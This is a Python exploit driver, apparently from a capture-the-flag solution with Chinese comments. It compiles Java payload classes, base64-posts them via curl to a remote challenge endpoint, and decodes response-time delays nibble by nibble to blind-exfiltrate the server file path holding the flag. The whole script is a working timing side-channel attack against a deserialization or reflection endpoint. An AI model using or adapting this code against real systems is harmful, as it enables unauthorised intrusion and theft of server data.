#!/usr/bin/env python3
# pathread.py —— 驱动 FindPath.java，盲读出 flag 所在的【文件路径】
# 读完把路径写进 found_path.txt，供 ScanFile.java / flagread.py 使用
import os, re, subprocess, sys, time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
LATCH = os.path.join(os.path.dirname(ROOT), "originals", "latch.jar")
CLASSES = os.path.join(ROOT, "classes")
os.chdir(HERE)

HOST   = "http://challenge.imxbt.cn:31743/reflect/"
END    = 200     # 半字节上限（100 字符的路径足够）
GAP    = 1.0
WARMUP = 1

SRC      = "FindPath.java"
OUT      = "payload_path.txt"
PROGRESS = "path_progress.txt"
FOUND    = "found_path.txt"

HEX = "0123456789abcdef"

def set_idx(i):
    s = open(SRC, encoding="utf-8").read()
    s2, n = re.subn(r'(static\s+final\s+int\s+IDX\s*=\s*)\d+',
                    lambda m: m.group(1) + str(i), s)
    if n != 1:
        print(f"没找到 {SRC} 的 IDX 定义"); sys.exit(1)
    open(SRC, "w", encoding="utf-8").write(s2)

def make_payload():
    cls = os.path.splitext(os.path.basename(SRC))[0] + ".class"
    os.makedirs(CLASSES, exist_ok=True)   # 绝对路径：避免 os.chdir(HERE) 后在 codes/ 下建空壳 classes/
    r = subprocess.run(f"javac -cp '{LATCH}' -d '{CLASSES}' {SRC}",
                       shell=True, capture_output=True, text=True)
    if r.returncode:
        print(f"{SRC} 编译失败:\n" + r.stderr); sys.exit(1)
    r = subprocess.run(f"java -cp '{CLASSES}:{LATCH}' Gen '{CLASSES}/{cls}'",
                       shell=True, capture_output=True, text=True)
    if r.returncode or not r.stdout.strip():
        print("生成 payload 失败:\n" + r.stderr); sys.exit(1)
    return r.stdout.strip()

def post(b64):
    open(OUT, "w").write(b64)
    cmd = ('curl -s -o /dev/null -w "%{time_total}" -X POST '
           '--data-urlencode "b64@' + OUT + '" "' + HOST + '"')
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    try:
        return float(r.stdout.strip())
    except ValueError:
        print("curl 没返回时间:" + repr(r.stdout) + " " + r.stderr); sys.exit(1)

def decode(t):
    rem = round((t - 3.1) * 1000)
    h = max(0, min(15, round(rem / 300)))
    err = rem - 300 * h
    return (h, err) if abs(err) <= 150 else (None, None)

def joined(ns):
    return ''.join(chr(ns[j] | (ns[j+1] << 4)) for j in range(0, len(ns)-1, 2))

print(f"HOST={HOST}  END={END}  WARMUP={WARMUP}")

for _ in range(WARMUP):
    set_idx(0)
    tw = post(make_payload())
    print(f"预热 {_+1}/{WARMUP}: t={tw:.3f}（丢弃）", flush=True)
    time.sleep(GAP)

nibs = []
if os.path.exists(PROGRESS):
    for line in open(PROGRESS, encoding="utf-8"):
        m = re.match(r"\s*\d+\s+([0-9a-fA-F])", line)
        if m:
            nibs.append(int(m.group(1), 16))
    if nibs:
        print(f"检测到进度：已读 {len(nibs)} 半字节，从 idx={len(nibs)} 续读")

for i in range(len(nibs), END):
    set_idx(i)
    t = post(make_payload())
    if t > 8.5:
        print(f"[{i:3d}] t={t:.3f} 哨兵 -> 读完")
        break
    h, err = decode(t)
    if h is None:
        print(f"[{i:3d}] t={t:.3f} 解码无效（err={err}ms）-> 停止")
        break
    nibs.append(h)
    with open(PROGRESS, "a", encoding="utf-8") as f:
        f.write(f"{i} {HEX[h]}\n")
    if len(nibs) % 2 == 0:
        print(f"[{i-1:3d},{i:3d}] -> {joined(nibs)}", flush=True)
    time.sleep(GAP)

path = joined(nibs)
open(FOUND, "w", encoding="utf-8").write(path)
print(f"\n找到路径: {path}")
print(f"已写入 {FOUND}")
